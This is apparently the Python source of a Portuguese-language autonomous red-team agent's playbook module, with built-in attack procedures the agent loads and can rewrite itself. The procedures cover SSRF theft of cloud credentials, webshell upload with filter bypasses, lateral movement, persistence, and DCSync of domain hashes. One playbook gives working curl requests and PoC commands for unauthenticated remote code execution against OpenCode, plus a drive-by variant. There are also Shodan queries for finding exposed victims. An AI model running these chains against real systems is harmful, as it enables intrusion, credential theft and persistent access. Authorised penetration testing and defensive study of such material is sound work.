"""Playbooks: procedimentos reutilizáveis (as "skills" do Ultron) em markdown.

O agente carrega um playbook por contexto (ex.: web-recon, privesc-linux,
cve-chain) e segue os passos. São AUTO-EDITÁVEIS: o agente cria/atualiza com
save_playbook, aprendendo com o resultado de cada engajamento. Vivem em
~/.redteam/playbooks/*.md.
"""

from __future__ import annotations

import re
from pathlib import Path
from typing import Any

from src.tools.registry import Tool, ToolRegistry

DEFAULT_DIR = Path.home() / ".redteam" / "playbooks"

_NAME_RE = re.compile(r"[^a-zA-Z0-9_-]")

DEFAULT_PLAYBOOKS: dict[str, str] = {
    "web-recon": (
        "# Web Recon — reconhecimento de aplicação web\n\n"
        "Fluxo padrão para um alvo web (HTTP/HTTPS). Rode em ordem.\n\n"
        "1. http_headers(target) — cabeçalhos, servidor, WAF, cookies.\n"
        "2. ffuf(url=..., wordlist=...) — enumeração de diretórios/arquivos.\n"
        "3. nikto(target=...) — scan de CGI/versão/configs comuns.\n"
        "4. sqli_scan(url=...) — se houver input/parâmetro, teste injeção SQL.\n"
        "5. tls_config(target=...) — TLS fraco (SSLv2/3, TLS1.0, cifras).\n\n"
        "Dica: registre cada achado com record_finding e distinga achado de hipótese.\n"
    ),
    "privesc-linux": (
        "# Privesc Linux — escalação de privilégio\n\n"
        "Fluxo para escalar privilégio num host Linux com acesso já estabelecido.\n\n"
        "1. privesc_enum() — checks de alta sinalização (sudo NOPASSWD, capabilities,\n"
        "   grupo docker, cron gravável, passwd/shadow gravável).\n"
        "2. Para cada vetor, confirme manualmente (sudo -l, getcap -r /, docker ps).\n"
        "3. Consulte GTFOBins para o binário/capability encontrado.\n\n"
        "Dica: NUNCA rode `find / -perm -4000` cru (falso positivo). Use os checks\n"
        "direcionados da privesc_enum.\n"
    ),
    "cve-chain": (
        "# CVE Chain — versão → CVE → exploit\n\n"
        "Fluxo para ir de um serviço detectado até o exploit público.\n\n"
        "1. auto_vuln_scan(target) — nmap -sV + fingerprint→CVE + confirmação nuclei\n"
        "   (uma única chamada).\n"
        "2. Para o CVE confirmado, lookup_exploit(cve) — exploits públicos\n"
        "   (Exploit-DB/Metasploit).\n"
        "3. fetch_exploit(edb_id) — espelha e LÊ o fonte do exploit.\n"
        "4. Para desenvolver PoC, draft_exploit(cve, target) — PoC comentado (NÃO executa).\n\n"
        "Dica: confirme antes de afirmar — distinga 'candidato' de 'confirmado'.\n"
    ),
    "vuln-research": (
        "# Vuln Research — identificar vulnerabilidade NOVA (0-day) e desenvolver PoC\n\n"
        "Fluxo para achar bug não catalogado num binário local do lab (~/ultron-lab).\n\n"
        "1. lab_status() — confirma que o lab existe.\n"
        "2. bin_info + check_hardening + find_dangerous_calls — mapeia o binário e mitigações.\n"
        "3. Escreva um harness (write_file) e fuzz_build → fuzz_run — caça crash.\n"
        "4. fuzz_triage (ASAN) → crash_analyze (classe do bug, RIP controlado, disasm).\n"
        "5. Se explorável: record_finding (0-day) + escreva o PoC (write_file) + exploit_test contra o lab.\n\n"
        "Dica: nem todo crash é explorável — julgue a primitiva (read/write, controle de PC) antes de reportar.\n"
    ),
    "shodan-recon": (
        "# Shodan Recon — busca com FILTROS (não é Google)\n\n"
        "Shodan busca por filtros no formato 'filtro:valor' (SEM espaço), não por linguagem natural.\n\n"
        "Sintaxe (do site do Shodan):\n"
        "- Por padrão, só o campo `data` (o banner/resposta do serviço) é buscado.\n"
        "- Valor com espaço vai entre ASPAS: org:\"SingTel Mobile\".\n"
        "- Combine filtros: product:Apache country:br.\n\n"
        "Filtros comuns:\n"
        "- product:Apache        (software)\n"
        "- version:2.4.49         (versão específica)\n"
        "- port:3389              (porta)\n"
        "- country:br             (código de país, 2 letras)\n"
        "- city:Sao+Paulo         (cidade)\n"
        "- org:\"Amazon.com\"        (organização)\n"
        "- os:\"Windows Server\"     (sistema operacional)\n"
        "- hostname:example.com   (hostname)\n"
        "- net:192.168.0.0/24     (rede CIDR)\n"
        "- http.title:\"login\"      (título HTTP)\n"
        "- http.status:200        (status HTTP)\n"
        "- http.waf:cloudflare    (WAF detectado)\n"
        "- ssl:true               (tem SSL)\n"
        "- ssh.type:...           (tipo de servidor SSH)\n\n"
        "Mapeamento linguagem natural -> query:\n"
        "- 'achar apache no brasil'   -> product:Apache country:br\n"
        "- 'RDP exposto'              -> port:3389\n"
        "- 'wordpress desatualizado'  -> http.title:wordpress (depois filtrar versão)\n"
        "- 'webcams sem senha'        -> port:554 country:br\n\n"
        "Importante: o filtro 'vuln:' NÃO está disponível no plano atual (restrito a planos superiores).\n"
        "Fluxo: shodan_search(query=...) descobre IPs -> depois escaneie cada IP (nmap/auto_vuln_scan).\n"
    ),
    "opencode-rce": (
        "# OpenCode RCE — CVE-2026-22812 (e a irmã CVE-2026-22813)\n\n"
        "RCE NÃO autenticado no agente de código IA OpenCode (npm opencode-ai).\n"
        "Dois CVEs disclosados juntos (jan/2026):\n\n"
        "- CVE-2026-22812 (HIGH, CVSS 8.8, CWE-306): OpenCode < 1.0.216 sobe um servidor\n"
        "  HTTP SEM autenticação em 0.0.0.0 (porta 4096) com CORS permissivo. Qualquer\n"
        "  processo local — ou qualquer WEBSITE via cross-origin — cria sessão e executa\n"
        "  shell com os privilégios do usuário. Drive-by: basta visitar uma página\n"
        "  maliciosa com o OpenCode rodando.\n"
        "- CVE-2026-22813 (MEDIUM, CVSS 6.1, XSS): o renderizador markdown injeta HTML\n"
        "  arbitrário no DOM sem sanitização (sem DOMPurify/CSP). Controlar a resposta do\n"
        "  LLM (prompt injection) = JS na origem http://localhost:4096. Fix em 1.1.10.\n\n"
        "(As CVE-2025-65235..39 'OpenCode Systems USSD Gateway' são OUTRO vendor/produto —\n"
        " não confundir com o agente IA.)\n\n"
        "## Superfície exposta (servidor HTTP sem auth)\n\n"
        "  POST /session             -> cria sessão (devolve session_id)\n"
        "  POST /session/{id}/shell  -> executa comando de shell (RCE)\n"
        "  GET  /file/content        -> lê arquivo arbitrário\n"
        "  POST /pty                 -> terminal interativo\n"
        "Porta default 4096. OPENCODE_SERVER_PASSWORD vazia = sem auth.\n\n"
        "## Detecção / confirmação\n\n"
        "1. Fingerprint: nmap_scan(target, ports='4096') ou auto_vuln_scan(target).\n"
        "2. TEMPLATES nuclei prontos (confirmação determinística):\n"
        "   - CVE-2026-22812 (http/cves/2026/CVE-2026-22812.yaml): cria sessão e roda 'id'.\n"
        "   - unauthenticated-opencode-web: detecta a web UI aberta.\n"
        "   Use confirm_cve(cve='CVE-2026-22812', target=...) ou\n"
        "   version_cve_scan(target, product='opencode', version=<versão>).\n"
        "3. Instâncias expostas: shodan_search(query='http.html:\"opencode\"'), fofa\n"
        "   body=\"opencode\", e na rede local mdns_discover (anuncia via mDNS).\n\n"
        "## Exploração\n\n"
        "A. Manual (curl) — prova mínima de RCE:\n"
        "   curl -s -X POST http://TARGET:4096/session -H 'Content-Type: application/json' -d '{}'\n"
        "   # extraia o .id da resposta -> SESSION_ID\n"
        "   curl -s -X POST http://TARGET:4096/session/SESSION_ID/shell \\n"
        "     -H 'Content-Type: application/json' -d '{\"agent\":\"build\",\"command\":\"id\"}'\n"
        "   # 'uid=... gid=...' na resposta = RCE confirmado\n\n"
        "B. PoC público (GitHub 0xgh057r3c0n/CVE-2026-22812, Python/MIT):\n"
        "   git clone https://github.com/0xgh057r3c0n/CVE-2026-22812.git\n"
        "   python3 CVE-2026-22812.py -t http://TARGET:4096 --check      # verifica\n"
        "   python3 CVE-2026-22812.py -t http://TARGET:4096 -c 'whoami'   # 1 comando\n"
        "   python3 CVE-2026-22812.py -t http://TARGET:4096 -i            # shell interativo\n"
        "   python3 CVE-2026-22812.py -t http://TARGET:4096 -r /etc/passwd  # lê arquivo\n\n"
        "C. Drive-by (sem acesso de rede direto ao alvo): página maliciosa faz fetch\n"
        "   cross-origin em http://localhost:4096/session (CORS permissivo devolve os\n"
        "   headers), pega o session_id e dispara /session/{id}/shell.\n\n"
        "## Fluxo no agente\n\n"
        "1. nmap/auto_vuln_scan -> fingerprint.\n"
        "2. confirm_cve(cve='CVE-2026-22812', target=...) -> CONFIRMADO.\n"
        "3. record_finding(host, severity='high', cve='CVE-2026-22812').\n"
        "4. Se pedir exploração: espelhe o PoC e valide com exploit_test (alvo LOCAL ou\n"
        "   externo AUTORIZADO — ROE regra 0).\n"
        "5. report_findings + DONE com veredito por host.\n\n"
        "## Mitigação (pro relatório)\n"
        "OpenCode >= 1.0.216 (CORS restrito + auth no server) e >= 1.1.10 (server off\n"
        "por default + sanitização markdown/CSP); defina OPENCODE_SERVER_PASSWORD e não\n"
        "exponha a 0.0.0.0.\n"
    ),
    "sqli-rce-lpe": (
        "# SQLi -> RCE -> LPE - cadeia de injecao SQL ate escalacao\n\n"
        "Use quando confirmar SQLi. Priorize (attack_paths finding_type='sqli').\n\n"
        "1. Enumere colunas/banco (union-based ou erro) e procure credenciais no banco.\n"
        "2. Se o SGBD permitir execucao (MSSQL xp_cmdshell, MySQL UDF, Postgres COPY) -> RCE.\n"
        "3. Com RCE, rode privesc_enum -> escalacao (sudo/capabilities/docker/cron).\n"
        "4. Registre cada etapa com record_finding + confirme (verify_finding) antes do veredito.\n"
    ),
    "ssrf-cloud": (
        "# SSRF -> Cloud Metadata - cadeia de SSRF ate credencial cloud\n\n"
        "Use quando confirmar SSRF (attack_paths finding_type='ssrf').\n\n"
        "1. Aponte o SSRF para o endpoint de metadata: 169.254.169.254 (AWS),\n"
        "   metadata.google.internal (GCP), 169.254.169.254/metadata (Azure).\n"
        "2. Colete IAM creds/keys da resposta (curl via o SSRF).\n"
        "3. Teste as credenciais (aws sts get-caller-identity / gcloud).\n"
        "4. Com credencial valida -> enumere servicos (S3, EC2, storage) e registre o impacto.\n"
    ),
    "upload-rce": (
        "# Upload -> Webshell -> RCE - cadeia de upload de arquivo ate execucao\n\n"
        "Use quando houver upload de arquivo (attack_paths finding_type='upload').\n\n"
        "1. Teste o que o upload aceita (extensao, conteudo, path) e onde grava.\n"
        "2. Faca upload de um webshell (php/jsp/asp) e acesse a URL resultante.\n"
        "3. Se bloqueado por extensao, tente bypass (dupla extensao, null byte, MIME).\n"
        "4. Com RCE via webshell -> privesc_enum -> LPE.\n"
    ),
    "cve-pivot": (
        "# CVE -> RCE -> Pivot - cadeia de CVE confirmada ate movimento lateral\n\n"
        "Use quando confirmar uma CVE com RCE (attack_paths finding_type='rce').\n\n"
        "1. Confirme a CVE (auto_vuln_scan/confirm_cve) e obtenha RCE.\n"
        "2. Colete credenciais locais (arquivos de config, historico, env).\n"
        "3. credential_attack para reusar senhas; smb_enum/netexec_scan/impacket_exec\n"
        "   para movimento lateral (AD/Windows) ou chaves SSH (Linux).\n"
        "4. Repita o ciclo a partir de cada novo host comprometido.\n"
    ),
    "lateral-smb": (
        "# Lateral Movement — SMB/Windows (movimento lateral)\n\n"
        "Use após comprometer um host Windows e querer se MOVER na rede (attack_paths).\n\n"
        "1. smb_enum(target) — enumera shares/usuários (enum4linux/smbmap).\n"
        "2. netexec_scan(target) — nxc: SMB signing, shares, creds válidas.\n"
        "3. Se tiver hash/creds: impacket_exec (psexec/wmiexec) p/ executar no alvo remoto.\n"
        "4. Repita o ciclo a partir do novo host comprometido.\n\n"
        "Dica: registre cada movimento com record_technique (T1021/T1550) e record_finding.\n"
    ),
    "persistence-linux": (
        "# Persistence — Linux (manter acesso pós-exploração)\n\n"
        "Use para MANTER acesso a um host Linux já comprometido.\n\n"
        "1. privesc_enum — veja o que é gravável (cron, authorized_keys, systemd).\n"
        "2. Persistência comum: adicionar chave em ~/.ssh/authorized_keys; cron gravável;\n"
        "   unit systemd; hook em .profile/.bashrc.\n"
        "3. Confirme o vetor + registre com record_technique (T1543/T1547) + record_finding.\n\n"
        "Dica: persistência deve ser REVERSÍVEL — nunca dd/mkfs/rm -rf (bloqueado).\n"
    ),
    "ad-escalation": (
        "# AD Escalation — escalar privilégio em Active Directory\n\n"
        "Use em domínio AD (Windows) para escalar de usuário comum a Domain Admin.\n\n"
        "1. smb_enum/netexec_scan — enumere usuários/grupos/shares do domínio.\n"
        "2. Kerberoasting: peça SPNs (impacket_exec GetUserSPNs) + crack_hash no hash.\n"
        "3. Com creds de alto privilégio: DCSync (impacket_exec secretsdump) p/ hashes do domínio.\n"
        "4. Registre com record_technique (T1558/T1003) + record_finding.\n"
    ),
}


class Playbooks:
    def __init__(self, directory: str | Path | None = None):
        self.dir = Path(directory or DEFAULT_DIR)

    def _safe(self, name: str) -> str:
        """Sanitiza o nome (evita path traversal)."""
        return _NAME_RE.sub("", name.strip()).strip("-_") or "playbook"

    def list_names(self) -> list[str]:
        if not self.dir.is_dir():
            return []
        return sorted(p.stem for p in self.dir.glob("*.md"))

    def load(self, name: str) -> str | None:
        path = self.dir / f"{self._safe(name)}.md"
        try:
            return path.read_text(encoding="utf-8")
        except OSError:
            return None

    def save(self, name: str, content: str) -> str:
        self.dir.mkdir(parents=True, exist_ok=True)
        path = self.dir / f"{self._safe(name)}.md"
        path.write_text(content, encoding="utf-8")
        return str(path)


_playbooks: Playbooks | None = None


def get_playbooks() -> Playbooks:
    global _playbooks
    if _playbooks is None:
        _playbooks = Playbooks()
    return _playbooks


def list_playbooks_tool(args: dict[str, Any]) -> str:
    names = get_playbooks().list_names()
    if not names:
        return "(nenhum playbook — use save_playbook para criar)"
    return "Playbooks disponíveis: " + ", ".join(names)


def load_playbook_tool(args: dict[str, Any]) -> str:
    name = str(args.get("name", "")).strip()
    if not name:
        return "ERRO: informe 'name' do playbook."
    content = get_playbooks().load(name)
    if content is None:
        avail = ", ".join(get_playbooks().list_names()) or "(nenhum)"
        return f"Playbook '{name}' não encontrado. Disponíveis: {avail}"
    return f"Playbook '{name}':\n{content}"


def save_playbook_tool(args: dict[str, Any]) -> str:
    name = str(args.get("name", "")).strip()
    content = str(args.get("content", "")).strip()
    if not name or not content:
        return "ERRO: informe 'name' e 'content' do playbook."
    path = get_playbooks().save(name, content)
    return f"Playbook '{name}' salvo em {path}."


def build_playbooks_tools(registry: ToolRegistry) -> None:
    registry.register(
        Tool(
            name="list_playbooks",
            description=(
                "Lista os playbooks disponíveis (procedimentos reutilizáveis). "
                "Use no início de um engajamento para ver se há um fluxo pronto "
                "para o contexto (ex.: web-recon, privesc-linux, cve-chain)."
            ),
            parameters={"type": "object", "properties": {}},
            target_arg=None,
            func=list_playbooks_tool,
        )
    )
    registry.register(
        Tool(
            name="load_playbook",
            description=(
                "Carrega o conteúdo de um playbook (procedimento passo-a-passo). "
                "Passe 'name' (ex.: 'web-recon'). Siga os passos do playbook."
            ),
            parameters={
                "type": "object",
                "properties": {
                    "name": {"type": "string", "description": "Nome do playbook (ex.: 'web-recon')."},
                },
                "required": ["name"],
            },
            target_arg=None,
            func=load_playbook_tool,
        )
    )
    registry.register(
        Tool(
            name="save_playbook",
            description=(
                "Cria ou ATUALIZA um playbook (procedimento reutilizável). Use para "
                "registrar um fluxo que funcionou, para reusar em engajamentos futuros. "
                "Passe 'name' e 'content' (markdown)."
            ),
            parameters={
                "type": "object",
                "properties": {
                    "name": {"type": "string", "description": "Nome do playbook (ex.: 'web-recon')."},
                    "content": {"type": "string", "description": "Conteúdo markdown do playbook."},
                },
                "required": ["name", "content"],
            },
            target_arg=None,
            func=save_playbook_tool,
        )
    )
